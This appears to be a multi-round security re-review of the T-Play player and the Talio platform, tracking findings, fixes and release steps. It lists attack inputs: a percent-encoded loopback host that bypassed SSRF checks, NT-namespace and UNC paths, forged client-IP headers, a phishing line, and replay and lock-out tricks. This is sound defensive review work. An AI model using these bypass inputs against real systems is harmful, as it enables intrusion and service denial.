| 2 Any file, share or scheme from remote origins | **Partly** (CONFIRMED) | UNC (both slash forms), `file:`, `tplay-backup:`, `ftp:`, `tcp:`, private IPs and `/etc/passwd` are now refused for `announce`, `play_stream`, Talio config and `set_plan`. A percent-encoded private host still passes (R3-5), and DNS names that point at private addresses are not checked (documented). |
| 3 Company-less staff reach every business | **Fixed** (CONFIRMED) | `staffnone` was denied reads and commands for business B. Staff whose `hotel` is the business number `"1"`, central admins, super admins and the owner keep access. |
| 4 Waiting-list flood | **Partly** (CONFIRMED) | One global cap became per-address and per-company pools, with expiry after 48 h. The pools can still be filled cheaply (R3-3). |
| 5 Join-code guessing | **Fixed**, but the fix opens a new attack (CONFIRMED) | 10 failures per address in 10 min, 300 overall, an 8-character minimum, expiry, a maximum use count, and refused devices stay refused. The overall limit is itself a denial-of-service attack (R3-1). |
| 6 approved_only bypass through the set-up | **Fixed** (CONFIRMED) | `mgra` writing a typed link or `email_to` into the set-up was denied. |
| 7 Cross-business `tplay_access` | **Fixed** (CONFIRMED) | Admin A writing `tplay_access/staffb` was denied. A planted record is ignored by `tplay_my_access`. |
| 8 PIN guessing | **Fixed** (CONFIRMED) | The count is now taken under a lock before the PIN is compared. A global budget of 20 tries a minute with a doubling lock, 6-digit PINs, and sessions. The global lock can itself be used to block the remote (R3-8). |
| 9 Plain HTTP | **Partly** (TRACED) | The key is no longer sent. The PIN is sent once at login, and the session token travels in clear text on every poll. Accepted as a residual risk with `control_bind`. |
| 10 Update integrity | **Fixed** (CONFIRMED) | A no-digest asset outside the GitHub release path is refused. A planted `.part` is rejected by the digest. The macOS quarantine flag is kept. Signer check on Windows. New problems on the update path: R3-6 and R3-7. |
| 11 Cache fills the disk | **Fixed** (CONFIRMED) | `TooBig` at the cap, and no `.part` is left. |
| 12 Settings import | **Fixed** (CONFIRMED) | PINs are no longer exported. `talio_url`, `network_key`, `control_on` and `remote_on` need consent. Out-of-range numbers are dropped. |
| 13 Device text in e-mails | **Partly** (CONFIRMED by the SQL test output) | One line, 120 characters at most. A short phishing line ("URGENT: sign in at https://evil.example") still reaches the business's inbox from Talio's own sender. Low. |
| 14 Remote playlists pointing at local paths | **Fixed** (CONFIRMED) | `/etc/passwd` now becomes `https://radio.example/etc/passwd`, and XSPF `file://` entries are dropped. |
| 15 File permissions | **Fixed** (CONFIRMED) | Files are 0600 and the folder 0700. Files from older versions are hardened at start. |
| 16 Redirect loop | **Fixed** (CONFIRMED) | `OSError: too many redirects`. |
| 17 View level writes | **Fixed** (SQL test PASS) | |
| 18 Player-box download | **Fixed** (TRACED and `tests/test_player_box.py`) | It needs a `sha256:` digest that matches. |
| 19 Socket squatting | **Fixed on Linux and macOS** (TRACED) | A private folder and `UserAccessOption`. Windows named pipes are unchanged. |
| 20 Zone names in e-mails | **Fixed** (TRACED and tests) | `mailer.one_line`. |
| B1 Relative redirects | **Fixed** (CONFIRMED) | Both the recorder and the smooth buffer follow `Location: /real`. |
| B2 Import ranges | **Fixed** (CONFIRMED) | Nothing is taken for volume 900, max_volume -5 or crossfade 99999. |
| B3 Refused waiting records | **Fixed** (function test) | They no longer count, and are deleted after 14 days. |
| B4 All-users silent update | **Partly** (TRACED) | `/CURRENTUSER` or `/ALLUSERS` is now passed. Inno accepts them because `dialog` implies `commandline`. The way the scope is detected breaks other installs (R3-6). |
| B5 Feed listener lock | **Fixed** (TRACED) | |
| B6 Results round trips | **Fixed** (TRACED) | One select for all results, and only this zone's own commands are updated. |

## New findings introduced or left by the fixes

### R3-1. High: anyone can block every business's join codes (Talio, CONFIRMED)

- **Place:** `supabase/functions/talio-tplay/index.ts:18-19` (`codeFailAll: 300` per 10 minutes, for all businesses) and
  `:80-81` (checked before the code is even looked up).
- **Scenario:** 300 wrong codes in 10 minutes are enough for the whole platform. That is 10 from each of 30 addresses, or
  fewer if the address headers can be forged (R3-2). From then on every real venue typing a correct code gets
  `429 Too many wrong join codes` until the window ends. Repeating 30 requests a minute keeps join codes closed for every
  business indefinitely. Join codes are the recommended way to join. Before the fix this attack did not exist.
- **Proof:** with the real function on a scratch database, after 300 wrong codes from 30 addresses, the right code from a new
  address got 429.
- **Required fix:**
  - Drop the global hard stop, or turn it into an alert for the owner rather than a refusal.
  - Keep the per-address limit.
  - Make brute force pointless by key size instead: codes of 12 or more symbols (about 2^60), with the expiry and use limits
    already added.
  - If a global brake is kept, apply it only to addresses that have failed before, never to an address on its first try.
- **Test:** in `tests/tplay_function.mjs`, after 300 failures from 30 addresses, a correct code from a fresh address joins
  (200), and the 11th failure from one address still gets 429.

### R3-2. Medium: rate limits trust address headers the caller may be able to set (Talio, TRACED; needs a staging test)

- **Place:** `supabase/functions/talio-tplay/index.ts:22`. The order is `cf-connecting-ip`, then `x-real-ip`, then the
  first `x-forwarded-for` entry.
- **Scenario:** if any one of these reaches the function unchanged from the client, every per-address limit can be avoided
  by sending a new value on each request. That covers 60 a minute, 10 wrong codes, 20 new devices an hour and 25 waiting.
  Only the global or per-company caps then remain. Locally, 200 guesses each with a different `x-forwarded-for` all got
  through to the 403 answer. Whether Supabase's gateway overwrites these headers could not be checked here: it needs a request
  to a staging project.
- **Required fix:**
  - Use only the header the platform guarantees. For Supabase Edge Functions, check which one, and take the last hop the
    gateway appends, not the first `x-forwarded-for` entry.
  - Ignore `x-real-ip` and `x-forwarded-for` when `cf-connecting-ip` is expected.
  - Add a per-token-prefix limit that does not depend on the address.
- **Test:** on staging, send `cf-connecting-ip: 1.2.3.4` and `x-forwarded-for: 5.6.7.8` from one machine. The address
  stored in `tplay_waiting.first_ip` must be the machine's real address.

### R3-3. Medium: one venue behind one public address cannot add players, and an attacker can still fill the pools (Talio, CONFIRMED)

- **Place:** `supabase/functions/talio-tplay/index.ts:18`, `:74`, `:119-124`.
- **Scenario 1 (venue NAT):**
  1. Waiting (not yet approved) T-Plays poll every 30 s with an unknown token, and every poll counts towards `ipPerMin: 60`.
  2. A hotel installing 31 or more zones without codes, behind one NAT address, therefore exceeds the limit.
  3. Beyond 25 waiting devices from that address (`waitingPerIp`), new ones get 429.
  4. While the counter is over the limit, a join code typed at that venue also gets 429. Every retry counts again, so the
     counter never drops.
  - **Proof:** 31 waiting players polling twice gave 22 answers of 429, after which a correct join code from the same
    address got 429.
- **Scenario 2 (flooding):** the per-company pool (100) and the "no business named" pool (50) can still be filled with a
  handful of addresses. With 3 addresses, 50 junk devices with no business name made an honest device whose business name
  did not match exactly get 429. The same works against one named company with 5 addresses.
- **Required fix:**
  - Do not count waiting devices whose hash is already in `tplay_waiting` towards `ipPerMin`. They are known, and they
    already have `hashPerMin`.
  - Always check join codes before the address limit, on their own per-address failure counter.
  - Raise `waitingPerIp` or make it per hour.
  - For the pools, keep the newest devices and drop the oldest silent ones instead of refusing new ones. Show admins a
    "flood" warning.
- **Test:**
  - 40 waiting devices behind one address keep getting 202, and a correct join code from that address joins.
  - 60 junk devices with no business name do not stop a new honest device.

### R3-4. Medium: honest set-ups from Talio are dropped without telling anyone (T-Play and Talio, CONFIRMED)

- **Place:**
  - T-Play: `tplay/sources.py:101-182`; `filter_config` at `:208-244` removes whole schedule items and announcements;
    `tplay/ui.py:2371` and following.
  - T-Play sends the reason as `results[].config_warning` (`tplay/talio.py`).
  - Talio: `supabase/functions/talio-tplay/index.ts:175` stores results as `{id, ok, error, at}`, so `config_warning` is
    thrown away. `src/tplay/TPlay.tsx` has no `config_warning` anywhere.
- **Scenario:** on a new computer that joined with a code, nothing is "known" yet. Talio's own form invites "a file path on
  that computer" and "Folder on that computer". Of what Talio sent, only the internet link survived; these were all removed:
  - a NAS radio `http://192.168.1.10:8000/live`
  - a folder schedule item `/srv/music/lobby` (`C:\Music\Lobby`)
  - an announcement `/srv/music/pool.mp3`

  The schedule became empty, so the zone stays silent in those hours. Talio shows the set-up as sent and the result as
  `ok: true`. Nobody learns why the music does not play until someone reads `t-play.log` on the venue PC. rtsp, mms, rtmp
  and srt links from Talio are refused too (`REMOTE_SCHEMES`). Existing set-ups are not affected: their sources are already
  "known".
- **Required fix:**
  - **Talio:** keep `config_warning` in `tplay_state.results`. Show it on the zone page ("Left out on the computer: …, allow it
    in T-Play › Settings").
  - **T-Play:** add an owner-chosen "music folders" list in Settings, with the user's Music folder as default, used as roots.
    Also expose `allow_private_streams` in the first-run set-up.
  - **T-Play:** keep an item that was refused as "blocked" in the status, so Talio can show it, instead of silently removing
    the item.
- **Tests:**
  - **T-Play:** a refused schedule item produces a `config_warning` result and a status entry.
  - **Talio function:** a result with `config_warning` is stored.
  - **`tests/tplay.mjs`:** the zone page shows the warning.

### R3-5. Low: a percent-encoded private address passes the source check (T-Play, CONFIRMED to the URL level)

- **Place:** `tplay/sources.py:73-85` (`is_private_host`) and `:184-195`.
- **Scenario:** for `http://%31%32%37.0.0.1:8000/x`, Python's `urlparse` hostname is `%31%32%37.0.0.1`, so it is not treated
  as an address and is allowed. Qt's `QUrl` decodes the host to `127.0.0.1`, and Qt opens that URL when the smooth buffer is
  off or falls back. `play_stream` accepted it. DNS names such as `nas.local` or `192-168-1-1.nip.io` also pass; that is
  documented.
- **Required fix:** reject any `%` or non-ASCII in the host, or check the host after normalising it the same way the player
  will (`QUrl(text).host()`). Optionally resolve the name once and refuse private answers, accepting that DNS can change.
- **Test:** `SourcePolicy().refusal("http://%31%32%37.0.0.1/x")` is not empty, and neither is it for
  `http://127.0.0.1%2e/`.

### R3-6. Medium: some honest per-user Windows installs can never update and download again every 6 hours (T-Play, CONFIRMED with simulated paths)

- **Place:** `tplay/updater.py:407-426` (`windows_install_scope`) and `:437-438`; retry loop in `tplay/ui.py:2483` and
  `:2556`.
- **Scenario:** the scope is guessed from the folder. A per-user install in any folder outside `%LOCALAPPDATA%` (for
  example `D:\Apps\T-Play`, chosen on the folder page, which the installer offers) is treated as an all-users install.
  Unless T-Play runs elevated, the result is "an administrator must update it". With `auto_update` on, T-Play downloads the
  full installer again at every check (6 h) and fails again each time, at bandwidth cost on venue lines. The same loop
  happens for real all-users installs run by a standard user.
- **Proof:** `windows_install_scope("/home/u/Apps/T-Play/T-Play.exe", local_app_data=".../AppData/Local", is_admin=False)`
  raised the administrator error.
- **Required fix:**
  - Read the scope from the uninstall key: HKCU `…\Uninstall\{AppId}_is1` means `/CURRENTUSER`, HKLM means `/ALLUSERS`.
    Compare its `InstallLocation` with the running folder.
  - When an update cannot be installed for a lasting reason, remember the version and do not download it again
    automatically. Show "needs an administrator" once.
- **Test:** with the HKCU key present and a custom folder, the scope is `/CURRENTUSER`. After one "administrator needed"
  result for version X, `check_for_updates` does not start another download of X.

### R3-7. Low/Medium: the Windows signer check compares the whole certificate subject (T-Play, CONFIRMED with a fake signer)

- **Place:** `tplay/updater.py:392-404`.
- **Scenario:** once releases are signed, any change in the certificate subject blocks every automatic update for good:
  added or changed L/O/C fields on renewal, a move from OV to EV, or a new CA. The same happens if one release is shipped
  unsigned because the CI secret is missing. A renewed certificate with an added `L=` field was refused. 0.5.4 does not
  have this check, so the first jump to the new version is not affected.
- **Required fix:** compare a pinned publisher name (CN or O) or a short list of known thumbprints, shipped in the app and
  updated with each release. Explain in the error how to install by hand. Make sure CI fails the release when signing
  secrets are missing.
- **Test:** a renewed subject with the same CN passes. A different CN fails. An unsigned installer, when the running copy is
  signed, fails.

### R3-8. Low: anyone on the network, or any website a staff member visits, can lock the phone remote (T-Play, CONFIRMED)

- **Place:** `tplay/netcontrol.py:46`, `:353-368`, `:266-273`.
- **Scenario:** 20 wrong PINs a minute from anywhere lock new logins for everyone, for up to an hour, doubling each time.
  An attacker can repeat this indefinitely. `/remote/login` reads a JSON body whatever the content type, so a cross-site
  `text/plain` POST from any web page opened on the venue network also counts as a failure. Sessions that are already
  signed in keep working, which limits the damage. After 20 tries, the right PIN from a new phone got `None`.
- **Required fix:**
  - Require `Content-Type: application/json` on `/remote/login`, and an `Origin` that matches or is absent.
  - Exempt addresses that already hold a session from the global lock.
  - Cap the lock at 5–10 minutes.
- **Test:** a `text/plain` login is refused with 415 and not counted. After a global lock, a phone with a valid session can
  still sign in again.

### R3-9. Low: one signed command can be replayed to other zones (T-Play, CONFIRMED)

- **Place:** `tplay/netcontrol.py:56-60`. The signature covers method, path, time, nonce and body, but not the zone it is
  meant for. Nonces are stored per player, in `fresh` at `:321`.
- **Scenario:** a device on the network that captures a signed `POST /command` (it is plain HTTP) can send it to every
  other zone within 120 s. Each player has never seen that nonce. The same goes for `set_plan`, a volume change or a pause.
  A signed `GET /status` captured by a fake zone can be replayed to a real zone to read its status without the key.
  `send_all` correctly skips unproven zones.
- **Proof:** one signed `volume 7` was accepted by two zones (both answered 200, both volumes became 7). The fake zone's
  signed GET passed authentication on the real zone.
- **Required fix:** add the target's `host:port`, or better the zone's own id from its last proven status, to the signed
  string. Refuse a request whose target does not match.
- **Test:** a request signed for port A and sent to port B gets 401.

### R3-10. Medium (usability): zone control fails when computer clocks differ by more than 2 minutes (T-Play, TRACED)

- **Place:** `tplay/netcontrol.py:43` and `:321-331`.
- **Scenario:** venue PCs without time sync, or with a dead clock battery, are often several minutes off. Every request
  between such computers is refused. The controller shows the 401 text, which does mention the clock. Before this fix such
  computers worked.
- **Required fix:**
  - Put the player's own time in every 401 answer (it is not a secret).
  - Have the controller sign with the clock offset it learned from that player. Nonces still prevent replay within the
    window, and the offset is checked against the signed answer.
  - Or use a challenge in place of the timestamp: GET `/nonce`, then sign it.
- **Test:** a controller 10 minutes ahead still controls the zone after one round trip. A replayed request is still refused.

### R3-11. Low: older and newer versions cannot control each other (T-Play, by design; needs release notes)

- **Scenario:**
  - 0.5.4 controllers send `X-TPlay-Key`; new players refuse it.
  - New controllers require `X-TPlay-Proof`; 0.5.4 players do not send it.
  - Updates run at different times on each computer (checked every 6 h, and some computers have auto-update off), so a
    multi-computer venue loses zone control until every computer runs the new version.
  - Phone remotes must sign in again: the old stored PIN is deleted.
  - The first time Settings is saved with a 4-digit PIN and the remote on, the save is refused until the PIN is changed to
    6 digits (`ui.py:3591`).
- **Required fix:** state this in the release notes and in the controller's error ("update every computer"; it already says
  so). Optionally accept the old header for a short transition when the owner ticks a box. Not recommended.

### R3-12. Low: property administrators no longer see devices that name their business (Talio, CONFIRMED)

- **Place:** `index.ts:127` (waiting records now have `hotel: ""`) together with `tplay_ok`.
- **Scenario:** a property admin of A cannot read `tplay_waiting` records that claim A. Only central admins can approve
  self-joined devices. This is the intended trade-off against finding 4. Businesses that rely on property admins must use
  join codes, and Talio's help text still offers "Without a code it shows above as waiting for approval".
- **Required fix:** change that text for property admins, or give them read-only rows marked "not checked" for their
  claimed company.
- **Test:** `tests/tplay.mjs` as a property admin: the help text matches what they can do.

### R3-13. Operational: staff logins with no company that resolves lose T-Play when the SQL is applied (Talio, CONFIRMED)

- **Scenario:** this is the intended fix for finding 3. A member with no `logins/<u>` record is also locked out (it was
  allowed before). Existing staff with an empty or stale `hotel` see an empty T-Play right after the SQL is applied. Central
  admins, super admins, property admins with the right company, and staff with a resolvable company (name or number) were
  all confirmed to keep access.
- **Required fix:** before applying, run the same query as `talio.tplay_unresolved_logins()` (the function only exists after
  the SQL is applied) and fix those logins' `hotel`.

### Windows-only paths still to test by hand

- **NT-namespace paths.** On Linux, `\??\UNC\host\share\a.mp3` is "not a full path". On Windows, `ntpath.isabs` is true and
  `abspath` gives `C:\??\UNC\…`. That path is allowed when a root is a drive root, for example a song kept directly in
  `C:\` or a fallback folder of `D:\`. Win32 then passes `\??\` straight through to the NT layer, which may open the share.
  **To check on Windows:** `SourcePolicy(roots=["C:\\"]).refusal(r"\??\UNC\h\s\a.mp3")`, and what Qt and FFmpeg open.
  **Fix either way:** refuse any path containing `?` or starting with `\` but not `\\`, and refuse roots that are drive roots.
- **Mapped network drives.** A drive such as `Z:\Music` is SMB underneath but looks local. It is allowed as a root only when
  the owner already uses it, which is acceptable.

## Verdicts

- **T-Play (`claude/security-fixes`): ready after fixes.** No new High finding. Must fix before release:
  - R3-6: the updater must not get stuck or download in a loop
  - R3-4: the T-Play side, so dropped sources are visible
  - R3-10: the clock tolerance, or a clear way out

  Should fix: R3-5, R3-9, R3-8 and R3-7. R3-11 needs release notes.
- **Talio (`claude/tplay-security`): ready after fixes.** Must fix before deploying the function:
  - R3-1, the global join-code denial of service (High)
  - R3-3, the venue NAT problem
  - R3-2, settle the address header on staging
  - R3-4, store and show `config_warning`

  The SQL file (`2026-12-13_tplay_security.sql`) is ready on its own, after the R3-13 clean-up.

## Order the owner must apply, deploy and release

1. **Talio, before anything:** in the SQL editor, list staff logins whose `hotel` does not resolve. Use the query inside
   `talio.tplay_unresolved_logins()` (`member.level in ('interact','view')` and `hotel_index(hotel)` is null, or no
   `logins/<u>`). Fix their company (R3-13).
2. **Talio code:** fix R3-1, R3-3 and R3-4 (function and TPlay.tsx). On a staging project, confirm which address header can
   be trusted (R3-2). Merge.
3. **Apply `supabase/sql/2026-12-13_tplay_security.sql`** after all the `2026-12-08_tplay_*` files. The live function
   (version 5) keeps working with it, and 0.5.4 players are not affected.
4. **Deploy the new `talio-tplay` function**, with JWT verification still off. It works with 0.5.4 players: the protocol is
   unchanged and 429/409 answers are retried. Check a join code and a waiting device from a real venue network.
5. **Deploy the Talio web app** (join-code limit fields, "not checked" claims, the `config_warning` display). It needs step 3,
   because the code-limit fields are only enforced by the new function.
6. **T-Play:** fix R3-6, R3-10 and the T-Play part of R3-4, then release 0.5.5 as a full GitHub release. Its assets carry
   GitHub's `sha256` digest, which the new updater requires unless it falls back to the release path. Do not ship an
   unsigned build after a signed one (R3-7). 0.5.4 copies update to it with the old updater, so the new checks do not block
   this first step.
7. **At each venue:** let every T-Play computer update on the same day (R3-11).
   - Phones sign in to the remote again.
   - Change PINs to 6 digits.
   - Where Talio sends NAS streams or local folders, tick "Let Talio … start streams from this network" or set the music
     folders (R3-4).
   - Where guest Wi-Fi shares the network, set "Listen only on this address".

---

# Round 4 (final)

Verified 13 Dec 2026, read-only. Commits checked: T-Play `claude/security-fixes` at `3841474`, Talio
`claude/tplay-security` at `4b98236`.

**Tests, all re-run here:**

- **T-Play:** `pytest`: 533 passed, 1 skipped.
- **Talio browser test:** `node tests/tplay.mjs`: PASS. It now also checks the `config_warning` banner and the flood notice.
- **Talio SQL:** the scratch PostgreSQL 16 was rebuilt with every file in round 1 order plus `2026-12-13_tplay_security.sql`.
  `tests/tplay_security.sql` gave 36 PASS, 0 FAIL.
- **Talio function:** `tests/tplay_function.mjs` gave PASS (33 checks).

The scratch database and all proof scripts were deleted afterwards.

## The round 3 findings, re-checked with my own proof scripts

| # | Verdict | Evidence |
|---|---------|----------|
| R3-1 Global join-code denial of service | **Fixed** (CONFIRMED) | After 300 wrong codes from 30 addresses, a right code from a new address joined (200). |
| R3-2 Address headers | **Fixed in code** (CONFIRMED locally) | `x-forwarded-for` is ignored unless `TPLAY_TRUST_XFF=1`, and then its last entry is used. What Supabase really sends must still be checked on staging (R4-5). |
| R3-3 Venue NAT and pool flooding | **Fixed** (CONFIRMED) | 40 waiting devices behind one address polled twice: 80 × 202. A join code from that address then joined (200). Junk no longer blocks; the oldest entries are dropped (see R4-4). |
| R3-4 Silent drops | **Fixed** (CONFIRMED by tests and code) | T-Play keeps the item it already had, never applies an empty schedule, and reports `status.blocked` and `config_warning`. Talio stores the warning and shows a banner. |
| R3-5 Percent-encoded host | **Fixed** (CONFIRMED) | `http://%31%32%37.0.0.1:8000/x` is refused. Side effect R4-6. |
| R3-6 Windows install scope | **Fixed** (TRACED) | The scope is read from the HKCU or HKLM uninstall entry's `InstallLocation`; without one, a writable folder counts as per-user. The scope is checked before downloading. |
| R3-7 Signer policy | **Fixed** (TRACED and tests) | The publisher name (CN, else O) is compared, without regard to case. |
| R3-8 PIN lock denial of service | **Fixed, with a weaker variant left** (CONFIRMED) | There is no lock-out any more. `/remote/login` needs JSON and the right Origin. See R4-3. |
| R3-9 Cross-zone replay | **Fixed** (CONFIRMED) | One signed command: zone A answered 200, zone B 401. |
| R3-10 Clock skew | **Fixed** (CONFIRMED) | A controller 10 minutes ahead still works: it learned an offset of -600 s and reports `clock_diff_s`. See R4-2. |
| R3-11 Old and new versions cannot control each other | Unchanged by design | Needs release notes. |
| R3-12 Property admins and waiting devices | **Fixed** (help text) | |
| R3-13 Staff with no resolvable company | **Fixed** (operational) | The pre-check query is at the top of the SQL file. Locked-out staff see "Your login has no business set". |

## Remaining findings

### R4-1. Medium: zone control through NAT or port forwarding now fails with "wrong network key" (T-Play, CONFIRMED)

- **Place:** `tplay/netcontrol.py`, `_meant_for_us`. The signed `Host` must equal the address the connection arrived on.
- **Scenario:** the controller in another building types the address it can reach, for example a router's public address,
  or a NAT'd site-to-site VPN address. The player sees its own LAN address on the socket, so every request is refused. 0.5.4
  controlled such zones. The error text says "wrong network key", which sends the owner looking in the wrong place.
- **Proof:** a correctly signed request for `203.0.113.5:<port>` gave 401 `wrong network key`.
- **Required fix:**
  - Bind the signature to the zone's identity instead of its address: the zone id from its last proven status, or a random
    zone id announced in the proof.
  - Or accept any target whose port matches and whose host is one of this computer's own addresses or an owner-listed alias.
  - Make the 401 say "this request was meant for another address".
- **Test:** a request signed for `203.0.113.5:P` and sent with that Host to zone P on 127.0.0.1 is accepted when it is bound
  by zone id, and refused by any other zone.

### R4-2. Low: the clock offset can be set by an unsigned 401 answer (T-Play, CONFIRMED)

- **Place:** `tplay/netcontrol.py`, `request()`. On a 401 with `clock_diff_s`, `_offsets[address]` is set from the body's
  `time` with no proof.
- **Scenario:** anyone who can answer for a zone's address (ARP spoofing on the venue LAN, or a fake zone on that address)
  can make the controller sign for any time, for example one hour ahead. Those signed requests never reach the real player,
  so their nonces are unknown to it. The attacker keeps them and replays them when their time becomes valid. That covers
  polls and any command the user sends in that period. It heals itself on the next real 401, but requires an active man in
  the middle. A fake answer made the controller sign the second request 3600 s in the future.
- **Required fix:**
  - The player signs its 401 time: `X-TPlay-Proof` over `nonce|time`. The controller accepts an offset only with a valid proof.
  - Cap offsets (for example ±1 day).
- **Test:** a fake 401 with `time = now+3600` and no proof leaves `clock_offset(address) == 0`.

### R4-3. Low/Medium: a PIN guesser slows real logins without limit, and guessing is still possible over days (T-Play, CONFIRMED)

- **Place:** `tplay/netcontrol.py`, `check_pin` (`slow_lock` plus `_sleep(1.0)` per try once 20 failures a minute are
  reached).
- **Scenario:**
  - **Slow logins:** every PIN check, right ones included, waits in one queue at one per second. With 20 queued wrong tries,
    a staff phone's right PIN took 20.8 s. A sustained guesser from 12 or more addresses makes the queue grow, which leaves
    the phone's fetch hanging and a server thread blocked per waiting request.
  - **Guessing:** the guesser gets 60 tries a minute. With two 6-digit PINs the expected time to hit one is about 3 days.
    The only signal is a status-bar message on the venue PC.
- **Required fix:**
  - Under the slowdown, refuse new tries from addresses that have never had a successful login (429 at once, no queue).
    Let known addresses pass without waiting.
  - Bound the queue.
  - Report "PIN guessing" to Talio as an alert, so the business hears of it.
- **Test:** with 40 queued wrong tries, a right PIN from an address that held a session before answers in under 1 s, and the
  41st new-address try gets 429 at once.

### R4-4. Low: junk sign-ups can keep a real device off the approval list (Talio, CONFIRMED)

- **Place:** `supabase/functions/talio-tplay/index.ts`. When a pool is full, the oldest `last_seen` entries are dropped.
- **Scenario:** a real waiting device polls every 30 s. 100 junk sign-ups claiming the same business, from 2 addresses, push
  it out. It comes back at its next poll, with a new `first_seen`, and is pushed out again while the flood continues. The
  administrator rarely sees it. Joining by code is not affected, and the flood notice is shown.
- **Required fix:**
  - Evict junk first: never-repolled entries, and entries from addresses that created many. Protect entries that have polled
    at least twice.
  - Keep `first_seen` across eviction.
- **Test:** after 100 junk claims, a device that has polled twice is still listed.

### R4-5. Medium (deploy gate): with no trusted address header, every per-address limit is off (Talio, CONFIRMED locally)

- **Place:** `supabase/functions/talio-tplay/index.ts`, `clientIp`, which returns null and so skips the per-address limits.
- **Scenario:** if Supabase does not deliver `cf-connecting-ip` or `x-real-ip` to the function:
  - one machine created 200 junk waiting devices without refusal (only eviction then protects)
  - 300 wrong join codes were all answered 403; guesses are only paused 2 s each after 100 in 10 min, and the pause does not
    slow a guesser who sends many requests at once

  Brute force then rests only on the 2^40 code space, with the expiry and use limits.
- **Required fix:** before deploying, check on staging which header the gateway sets and the caller cannot forge. Set
  `TPLAY_TRUST_XFF` only if `x-forwarded-for`'s last hop is the gateway's. If no trusted header exists, lengthen join codes
  to 12 symbols.
- **Test (staging):** a request with forged `cf-connecting-ip: 1.2.3.4` and `x-forwarded-for: 5.6.7.8` stores the
  machine's real address in `tplay_waiting.first_ip`.

### R4-6. Low: internationalised stream domains are refused from Talio (T-Play, CONFIRMED)

- **Place:** `tplay/sources.py`, `_link_refusal`, which refuses any non-ASCII host.
- **Scenario:** a station at a Thai or Lao domain written in its own script, for example `http://วิทยุ.example/live`, is
  refused unless it is written in punycode.
- **Required fix:** convert to punycode (`host.encode("idna")`) and check the converted host. Keep refusing `%` and `\`.
- **Test:** `refusal("http://วิทยุ.example/live") == ""` and the source is stored in its punycode form.

### R4-7. Low: the 2-second pause costs function time under a flood (Talio, TRACED)

- **Scenario:** each wrong code after 100 in 10 minutes sleeps 2 s inside the function. A flood of requests sent at once
  holds many invocations open, adding wall-clock time and cost. Database connections are not held during the sleep.
- **Required fix:** accept this, or answer 403 at once with `Retry-After` and rely on per-address limits once R4-5 is
  settled.

**Checked and found sound in this round:**

- `NeedsAdministrator`: the scope is checked before the 100 MB download, the blocked version is remembered, a manual update
  still works, and the next release is tried again.
- `InstallLocation` with a trailing backslash compares equal.
- The publisher name parser handles quoted CNs.
- Nonce retention (600 s) covers the full ±300 s window.
- The source policy's "kept the one it had" cannot be used by Talio to add anything that is not already on the computer.
- `tplay_settings/flood` has no company, so only central admins read it.
- Staff with a resolvable company, central admins, super admins and the owner keep access.

## Final verdicts

- **Talio (`claude/tplay-security`): ready to merge.** Deploying the function is gated on the staging header check (R4-5).
  R4-4 and R4-7 can follow later.
- **T-Play (`claude/security-fixes`): ready after fixes.**
  - Fix R4-1 before release: it breaks a feature that worked in 0.5.4. As a stopgap, check only the port and log the host.
  - R4-2, R4-3 and R4-6 are small and should go in the same release.
  - R3-11 needs release notes.

## Final order for the owner

1. **Talio: before applying anything**, run the read-only query at the top of `supabase/sql/2026-12-13_tplay_security.sql`
   and fix the `hotel` of each staff login it lists.
2. **Staging:** deploy the new `talio-tplay` function to a staging project and send one request with forged
   `cf-connecting-ip` and `x-forwarded-for`.
   - Keep the defaults if `first_ip` shows the real address.
   - Set `TPLAY_TRUST_XFF=1` only if `x-forwarded-for`'s last hop is the gateway.
   - If no header is trustworthy, lengthen join codes first (R4-5).
3. **Merge Talio** `claude/tplay-security`.
4. **Apply `2026-12-13_tplay_security.sql`** on production. The live function (v5) and 0.5.4 players keep working with it.
5. **Deploy the new `talio-tplay` function** to production, with JWT verification still off. 0.5.4 players work with it.
6. **Deploy the Talio web app** (`bundle.html` or the build). It needs step 4 and is best after step 5, because the
   `config_warning` banner and the flood notice read what the new function writes.
7. **T-Play:** fix R4-1 (and R4-2, R4-3, R4-6), merge `claude/security-fixes`, and release 0.5.5 as a GitHub release. The
   assets carry GitHub's `sha256` digest. Keep signing consistent: do not ship an unsigned build after a signed one. 0.5.4
   copies update to it with their old updater.
8. **At each venue, on the same day:**
   - Update every T-Play computer (old and new versions cannot control each other).
   - Phones sign in to the remote again.
   - Change PINs to 6 digits.
   - Where Talio sends LAN streams or local folders, allow private streams or add the folder on the computer.
   - Set both computers' clocks to automatic time.
   - Where guests share the network, set "Listen only on this address".

---

# Round 5 (final)

Verified 13 Dec 2026, read-only. Commits checked: T-Play `4c04a9f`, Talio `8119e5c`.

**Tests, all re-run here:** T-Play pytest 536 passed, 1 skipped. Talio `tests/tplay.mjs` PASS. On a rebuilt scratch
PostgreSQL (deleted afterwards), `tests/tplay_security.sql` gave 36 PASS, 0 FAIL, and `tests/tplay_function.mjs` gave PASS.

**Fixed, confirmed with my own proofs:**

- **R4-1:** the signature now names the zone id, not the address. A command signed for zone A gives 200 on A and 401 on B.
  An unsigned-for-any-zone ("no zone") signature works only for `GET /status`; on a state-changing POST it gives 401.
  The old `X-TPlay-Key` and TPlay1/TPlay2 signatures are no longer accepted, so there is no downgrade.
- **R4-2:** a 401 answer without the player's proof leaves the clock offset at 0, and offsets are capped at 1 hour.
- **R4-3:** the queue is gone and the PIN is checked first. A right PIN from an address that is not locked is answered at once.
- **R4-4:** a real device that has polled twice is not evicted.
- **R4-6:** domains in Thai or Lao script are converted to punycode.
- **R4-7:** the 2 s pause was removed.

**Remaining:**

| # | Sev. | Repo | Finding (proof) | Fix |
|---|------|------|-----------------|-----|
| R5-1 | Medium (deploy gate) | Talio | With no trusted address header, every caller shares the "unknown" bucket. 60 wrong codes in 10 min from one attacker made an honest right code get **429**, for every business, so the round 3 join-code denial of service returns. CONFIRMED. | Do the staging header check (R4-5) before deploying. If no header can be trusted, do not count wrong codes in the shared bucket at all; rely on 12-symbol codes and their expiry and use limits instead. |
| R5-2 | Low/Medium | Talio | Junk can make itself "protected" (poll twice, send a computer name, poll again within 10 min). 100 such entries from 2 addresses filled Hotel A's pool, and an honest new self-join for Hotel A got **429**. Joining by code still worked (200). CONFIRMED. | Protect only entries whose address has few entries (for example 5 or fewer). Or let the pool refuse the address that owns the most entries, not the newcomer. Point the 429 text at join codes. |
| R5-3 | Low | T-Play | Two computers with the same `zone_id` both accept the same signed command (200 and 200). This happens when the settings folder is copied with a disk image, a player-box clone or a restored copy. `zone_id` is not exported, but folder copies keep it. CONFIRMED. | Mix a machine identifier into the zone id (as streambackup does), or make a new id when the machine id changes. |
